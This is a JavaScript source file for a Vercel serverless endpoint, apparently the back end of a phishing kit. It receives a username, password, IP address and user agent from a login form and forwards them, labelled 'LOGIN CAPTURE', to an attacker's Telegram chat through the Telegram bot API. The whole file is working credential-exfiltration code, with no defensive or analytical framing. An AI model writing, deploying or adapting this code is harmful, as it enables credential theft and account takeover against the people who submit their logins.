// language: JavaScript, file: api/send.js, runtime: Vercel serverless
export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ error: 'method' });

  const { user, pass, ip, ua } = req.body || {};
  if (!user || !pass) return res.status(400).json({ error: 'missing' });

  const token = process.env.TG_TOKEN;
  const chat  = process.env.TG_CHAT;
  if (!token || !chat) return res.status(500).json({ error: 'env' });

  const msg =
    "📥 LOGIN CAPTURE\n" +
    "────────────────\n" +
    "👤 User : " + user + "\n" +
    "🔑 Pass : " + pass + "\n" +
    "🌐 IP   : " + (ip || 'unknown') + "\n" +
    "📱 UA   : " + (ua || 'unknown');

  const tg = await fetch("https://api.telegram.org/bot" + token + "/sendMessage", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: chat, text: msg })
  });

  if (!tg.ok) return res.status(502).json({ error: 'telegram' });
  return res.status(200).json({ ok: true });
}
